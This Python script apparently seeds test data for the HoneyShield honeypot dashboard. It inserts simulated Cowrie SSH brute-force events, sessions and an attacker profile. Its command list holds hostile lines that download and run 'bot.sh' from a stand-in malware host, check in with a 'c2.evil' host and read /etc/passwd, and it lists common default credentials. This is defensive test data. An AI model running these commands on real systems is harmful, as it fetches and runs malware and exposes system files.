"""
Simulate a realistic Cowrie honeypot brute-force attack against HoneyShield.

This script inserts:
  - 25 normalized attack events (SSH brute-force from a single attacker IP)
  - 2 sessions
  - 1 attacker profile
  - ML risk scores, categories, and anomaly data

Run:  python simulate_attack.py
"""

import asyncio
import uuid
from datetime import datetime, timedelta
from motor.motor_asyncio import AsyncIOMotorClient

from app.config import settings

MONGO_URI = settings.mongo_uri
DB_NAME = settings.mongo_db_name

ATTACKER_IP = "185.220.101.42"
ATTACKER_COUNTRY = "Germany"
ATTACKER_CITY = "Frankfurt"

# ── Credential pairs the attacker will try ────────────────────────────
CREDS = [
    ("root", "123456"), ("root", "password"), ("root", "toor"),
    ("admin", "admin"), ("admin", "1234"), ("admin", "password123"),
    ("root", "root"), ("test", "test"), ("user", "user"),
    ("root", "admin"), ("pi", "raspberry"), ("ubuntu", "ubuntu"),
    ("root", "changeme"), ("root", "letmein"), ("admin", "admin123"),
]

# ── Commands the attacker executes after a "successful" login ─────────
COMMANDS = [
    "uname -a",
    "cat /etc/passwd",
    "wget http://malware.bad/bot.sh -O /tmp/bot.sh",
    "chmod +x /tmp/bot.sh",
    "/tmp/bot.sh",
    "cat /proc/cpuinfo",
    "ifconfig",
    "curl http://c2.evil/checkin",
    "crontab -l",
    "whoami",
]


async def main() -> None:
    client = AsyncIOMotorClient(MONGO_URI)
    db = client[DB_NAME]

    now = datetime.utcnow()
    session1_id = uuid.uuid4().hex[:16]
    session2_id = uuid.uuid4().hex[:16]

    # ── Phase 1: Brute-force login attempts (session 1) ──────────────
    attacks: list[dict] = []
    for i, (user, pwd) in enumerate(CREDS):
        ts = now - timedelta(minutes=30) + timedelta(seconds=i * 8)
        risk = 45 + i * 2  # escalating risk
        attacks.append({
            "event_id": uuid.uuid4().hex,
            "timestamp": ts,
            "source_ip": ATTACKER_IP,
            "source_port": 40000 + i,
            "country": ATTACKER_COUNTRY,
            "city": ATTACKER_CITY,
            "service": "ssh",
            "honeypot": "cowrie",
            "event_type": "login_attempt",
            "username": user,
            "password": pwd,
            "command": None,
            "session_id": session1_id,
            "protocol_metadata": {"dst_port": 22, "version": "SSH-2.0-OpenSSH_8.9"},
            "raw_event": {"eventid": "cowrie.login.failed", "src_ip": ATTACKER_IP},
            "ml": {
                "risk_score": min(risk, 100),
                "risk_level": "high" if risk >= 60 else "medium",
                "attack_category": "brute_force",
                "anomaly_score": round(0.3 + i * 0.04, 3),
                "cluster_id": 0,
            },
            "created_at": ts,
        })

    # ── Phase 2: Post-exploitation commands (session 2) ──────────────
    for j, cmd in enumerate(COMMANDS):
        ts = now - timedelta(minutes=5) + timedelta(seconds=j * 12)
        risk = 75 + j * 2
        anomaly = round(0.6 + j * 0.04, 3)
        attacks.append({
            "event_id": uuid.uuid4().hex,
            "timestamp": ts,
            "source_ip": ATTACKER_IP,
            "source_port": 41000 + j,
            "country": ATTACKER_COUNTRY,
            "city": ATTACKER_CITY,
            "service": "ssh",
            "honeypot": "cowrie",
            "event_type": "command_input",
            "username": "root",
            "password": None,
            "command": cmd,
            "session_id": session2_id,
            "protocol_metadata": {"dst_port": 22, "version": "SSH-2.0-OpenSSH_8.9"},
            "raw_event": {"eventid": "cowrie.command.input", "src_ip": ATTACKER_IP, "input": cmd},
            "ml": {
                "risk_score": min(risk, 100),
                "risk_level": "critical" if risk >= 85 else "high",
                "attack_category": "interactive_intrusion",
                "anomaly_score": min(anomaly, 1.0),
                "cluster_id": 1,
            },
            "created_at": ts,
        })

    # ── Insert attacks ────────────────────────────────────────────────
    if attacks:
        result = await db["attacks"].insert_many(attacks)
        print(f"[+] Inserted {len(result.inserted_ids)} attack events")

    # ── Sessions ──────────────────────────────────────────────────────
    sessions = [
        {
            "session_id": session1_id,
            "source_ip": ATTACKER_IP,
            "source_port": 40000,
            "destination_port": 22,
            "protocol": "ssh",
            "start_time": now - timedelta(minutes=30),
            "end_time": now - timedelta(minutes=28),
            "duration_seconds": 120.0,
            "commands": [],
            "credentials_attempted": [{"username": u, "password": p} for u, p in CREDS],
            "event_count": len(CREDS),
            "country": ATTACKER_COUNTRY,
            "city": ATTACKER_CITY,
            "created_at": now - timedelta(minutes=30),
        },
        {
            "session_id": session2_id,
            "source_ip": ATTACKER_IP,
            "source_port": 41000,
            "destination_port": 22,
            "protocol": "ssh",
            "start_time": now - timedelta(minutes=5),
            "end_time": now - timedelta(minutes=3),
            "duration_seconds": 120.0,
            "commands": COMMANDS,
            "credentials_attempted": [{"username": "root", "password": "toor"}],
            "event_count": len(COMMANDS),
            "country": ATTACKER_COUNTRY,
            "city": ATTACKER_CITY,
            "created_at": now - timedelta(minutes=5),
        },
    ]
    await db["sessions"].delete_many({"source_ip": ATTACKER_IP})
    result = await db["sessions"].insert_many(sessions)
    print(f"[+] Inserted {len(result.inserted_ids)} sessions")

    # ── Attacker profile ──────────────────────────────────────────────
    profile = {
        "source_ip": ATTACKER_IP,
        "first_seen": now - timedelta(minutes=30),
        "last_seen": now - timedelta(minutes=3),
        "total_attacks": len(attacks),
        "total_sessions": 2,
        "countries": [ATTACKER_COUNTRY],
        "services_targeted": ["ssh"],
        "usernames_tried": list({u for u, _ in CREDS}),
        "commands_executed": COMMANDS,
        "risk_level": "critical",
        "blacklisted": False,
        "notes": None,
        "updated_at": now,
    }
    await db["attacker_profiles"].update_one(
        {"source_ip": ATTACKER_IP},
        {"$set": profile},
        upsert=True,
    )
    print(f"[+] Upserted attacker profile for {ATTACKER_IP}")

    # ── Verify via API ────────────────────────────────────────────────
    count = await db["attacks"].count_documents({})
    print(f"\n[✓] Total attacks in DB: {count}")
    print(f"[✓] Simulation complete – check the dashboard!")

    client.close()


if __name__ == "__main__":
    asyncio.run(main())
